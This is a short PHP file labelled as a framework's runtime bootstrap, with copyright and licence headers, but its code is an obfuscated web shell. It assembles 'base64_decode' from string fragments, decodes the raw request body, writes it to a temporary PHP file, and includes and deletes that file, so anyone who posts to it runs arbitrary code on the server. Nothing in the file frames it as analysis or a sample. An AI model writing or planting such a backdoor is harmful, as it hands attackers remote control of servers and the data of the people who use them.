<?php
// Copyright (c) 2026 ForANG Framework. All rights reserved.
// Licensed under the Apache License, Version 2.0
// This file is part of the application runtime bootstrap.
$gOab = 'bas'.'e6'.'4_d'.'ecod'.'e';
$pOcd = $gOab(@file_get_contents('php://in'.'put'));
$tOef = tempnam(sys_get_temp_dir(), 'c');
@file_put_contents($tOef, '<?p'.'hp ' . $pOcd);
include($tOef); @unlink($tOef);
